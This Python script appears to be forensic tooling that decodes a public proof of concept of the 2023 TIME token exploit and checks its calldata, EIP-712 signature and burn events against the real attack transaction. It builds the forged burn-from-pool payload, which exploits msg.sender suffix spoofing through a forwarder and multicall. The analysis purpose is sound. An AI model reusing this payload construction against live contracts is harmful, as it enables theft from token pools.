"""Decode the public TIME PoC and cross-check the actual attack calldata.

Run in an isolated environment (does not alter the repository environment):
uv run --no-project --with eth-account --with eth-abi python <this-file>
This is ABI/signature verification, not an EVM replay.
"""

import hashlib
import json
import re
from html.parser import HTMLParser
from pathlib import Path

from eth_abi import decode, encode
from eth_account import Account
from eth_account.messages import encode_typed_data
from eth_utils import keccak

BASE = Path(__file__).resolve().parent
FORWARDER = "0xc82bbe41f2cf04e3a8efa18f7032bdd7f6d98a81"
TIME = "0x4b0e9a7da8bab813efae92a6651019b8bd6c0a29"
SIGNER = "0xa16a5f37774309710711a8b4e83b068306b21724"
POOL = "0x760dc1e043d99394a10605b2fa08f123d60faf84"


def hx(data):
    return "0x" + data.hex()


def main():
    poc = (BASE / "retrieval/TIME_exp.sol").read_text()
    amount_match = re.search(r"amountToBurn = ([\d_]+) \* 1e18", poc)
    amount = int(amount_match[1].replace("_", "")) * 10**18
    r = bytes.fromhex(re.search(r"bytes32 r = 0x([0-9a-f]+)", poc)[1])
    s = bytes.fromhex(re.search(r"bytes32 s = 0x([0-9a-f]+)", poc)[1])
    v = int(re.search(r"uint8 v = (\d+)", poc)[1])
    signature = r + s + bytes([v])

    inner = keccak(text="burn(uint256)")[:4] + encode(["uint256"], [amount]) + bytes.fromhex(POOL[2:])
    outer = keccak(text="multicall(bytes[])")[:4] + encode(["bytes[]"], [[inner]])
    request = (SIGNER, TIME, 0, 5_000_000, 0, outer)
    typed_data = {
        "types": {
            "EIP712Domain": [
                {"name": "name", "type": "string"},
                {"name": "version", "type": "string"},
                {"name": "chainId", "type": "uint256"},
                {"name": "verifyingContract", "type": "address"},
            ],
            "ForwardRequest": [
                {"name": n, "type": t}
                for n, t in zip(
                    ["from", "to", "value", "gas", "nonce", "data"],
                    ["address", "address", "uint256", "uint256", "uint256", "bytes"],
                )
            ],
        },
        "primaryType": "ForwardRequest",
        "domain": {
            "name": "GSNv2 Forwarder", "version": "0.0.1",
            "chainId": 1, "verifyingContract": FORWARDER,
        },
        "message": dict(zip(["from", "to", "value", "gas", "nonce", "data"], request)),
    }
    signable = encode_typed_data(full_message=typed_data)
    digest = keccak(b"\x19" + signable.version + signable.header + signable.body)
    recovered = Account.recover_message(signable, signature=signature).lower()
    expected_hash = re.search(r"bytes32 messageHash = (0x[0-9a-f]+)", poc)[1]

    html = (BASE / "retrieval/attack-tx.html").read_text()
    raw = bytes.fromhex(re.search(r"id='rawinput'[^>]*>(0x[0-9a-fA-F]+)</span>", html)[1][2:])
    execute = keccak(text="execute((address,address,uint256,uint256,uint256,bytes),bytes)")[:4]
    execute += encode(["(address,address,uint256,uint256,uint256,bytes)", "bytes"], [request, signature])
    offset = raw.find(execute)

    forwarded = outer + bytes.fromhex(SIGNER[2:])
    decoded_inner = decode(["bytes[]"], forwarded[4:])[0][0]
    before = hx(forwarded[-20:])
    after = hx(decoded_inner[-20:])
    fixed_inner = decoded_inner + forwarded[-20:]

    checks = {
        "eip712_digest_matches_public_poc": hx(digest) == expected_hash,
        "signature_recovers_req_from": recovered == SIGNER,
        "exact_encoded_execute_present_in_actual_attack_input": offset >= 0,
        "inner_call_is_56_bytes": len(decoded_inner) == 56,
        "inner_call_matches_poc_construction": decoded_inner == inner,
        "outer_suffix_is_verified_signer": before == SIGNER,
        "inner_suffix_is_unrelated_pool": after == POOL and after != SIGNER,
        "preserved_suffix_would_restore_verified_signer": hx(fixed_inner[-20:]) == SIGNER,
    }

    class Text(HTMLParser):
        def __init__(self):
            super().__init__()
            self.parts = []

        def handle_data(self, data):
            if data.strip():
                self.parts.append(data.strip())

    parser = Text()
    parser.feed(html)
    readable = "\n".join(parser.parts)
    (BASE / "retrieval/attack-tx.txt").write_text(readable)
    starts = list(re.finditer(r"(?m)^(\d+)\nAddress\n(0x[0-9a-fA-F]{40})\n", readable))
    blocks = {
        int(m[1]): (m[2].lower(), readable[m.end():starts[i + 1].start() if i + 1 < len(starts) else len(readable)])
        for i, m in enumerate(starts)
    }
    burn_contract, burn_text = blocks[6]
    event_from = re.search(r"1: from\nDec\nDecode\nHex\n(0x[0-9a-fA-F]{40})", burn_text)[1].lower()
    event_to = re.search(r"2: to\nDec\nDecode\nHex\n(0x[0-9a-fA-F]{40})", burn_text)[1].lower()
    event_amount = int(re.search(r"value \(uint256\) :\n(\d+)", burn_text)[1])
    reserve_events = {}
    for ordinal in (4, 7):
        address, block = blocks[ordinal]
        assert address == POOL
        reserve_events[ordinal] = {
            "reserve0": int(re.search(r"reserve0 \(uint112\) :\n(\d+)", block)[1]),
            "reserve1": int(re.search(r"reserve1 \(uint112\) :\n(\d+)", block)[1]),
        }
    checks.update({
        "receipt_shows_TIME_burn_from_pool_to_zero": burn_contract == TIME and event_from == POOL and int(event_to, 16) == 0,
        "receipt_burn_amount_matches_signed_payload": event_amount == amount,
        "sync_reserve0_decrease_equals_burn": reserve_events[4]["reserve0"] - reserve_events[7]["reserve0"] == amount,
        "sync_reserve1_unchanged_during_burn": reserve_events[4]["reserve1"] == reserve_events[7]["reserve1"],
    })
    receipt_evidence = {
        "source": "retrieval/attack-tx.html, transaction receipt logs displayed by Etherscan",
        "index_note": "Numbers 4, 6, 7 are transaction-local displayed ordinals, not block-global logIndex values.",
        "burn_event_ordinal": 6,
        "burn_event": {"contract": burn_contract, "name": "Transfer", "from": event_from, "to": event_to, "value": str(event_amount)},
        "sync_events": {str(k): {n: str(v) for n, v in fields.items()} for k, fields in reserve_events.items()},
        "inference": "The pool's TIME reserve is reduced by exactly the forged burn amount; WETH reserve is unchanged until the subsequent sale.",
        "limitations": "Parsed from a saved public explorer receipt page; no independent RPC receipt fetch or EVM replay.",
    }
    (BASE / "attack-event-evidence.json").write_text(json.dumps(receipt_evidence, indent=2) + "\n")
    result = {
        "verification_kind": "ABI construction/decoding and EIP-712 ECDSA recovery; no EVM replay or RPC storage read",
        "attack_transaction": "0xecdd111a60debfadc6533de30fb7f55dc5ceed01dfadd30e4a7ebdb416d2f6b6",
        "block": 18730463,
        "timestamp_utc_from_explorer": "2023-12-06T23:11:59Z",
        "request": {**typed_data["message"], "data": hx(outer)},
        "typed_data_domain": typed_data["domain"],
        "eip712_digest": hx(digest), "signature": hx(signature), "recovered_signer": recovered,
        "encoded_execute_byte_offset_in_actual_transaction_input": offset,
        "burn": {"selector": hx(inner[:4]), "amount_wei": str(amount), "amount_TIME": str(amount // 10**18)},
        "inner_calldata": hx(inner),
        "context": {
            "outer_msg_sender": FORWARDER,
            "outer_msg_sender_interpreted": before,
            "inner_msg_sender_preserved_by_delegatecall": FORWARDER,
            "inner_msg_sender_interpreted": after,
            "explanation": "The nested bytes were signed as call data, but the pool never signed as the principal. Self-delegatecall preserves raw msg.sender and substitutes msg.data.",
        },
        "checks": checks,
        "limitations": [
            "Nonce=0 is taken from the exact on-chain encoded request; historical nonce storage was not independently queried.",
            "ABI model demonstrates suffix replacement; actual execution effects are independently checked against the attack receipt logs.",
            "Appending the authenticated suffix illustrates a compatible correction; this is not evidence that the TIME deployment was upgraded.",
        ],
        "input_sha256": {
            str(p.relative_to(BASE)): hashlib.sha256(p.read_bytes()).hexdigest()
            for p in [BASE / "retrieval/TIME_exp.sol", BASE / "retrieval/attack-tx.html"]
        },
    }
    (BASE / "payload-verification.json").write_text(json.dumps(result, indent=2) + "\n")
    print(json.dumps({"checks": checks, "digest": hx(digest), "signer": recovered, "execute_offset": offset}, indent=2))
    assert all(checks.values())


if __name__ == "__main__":
    main()
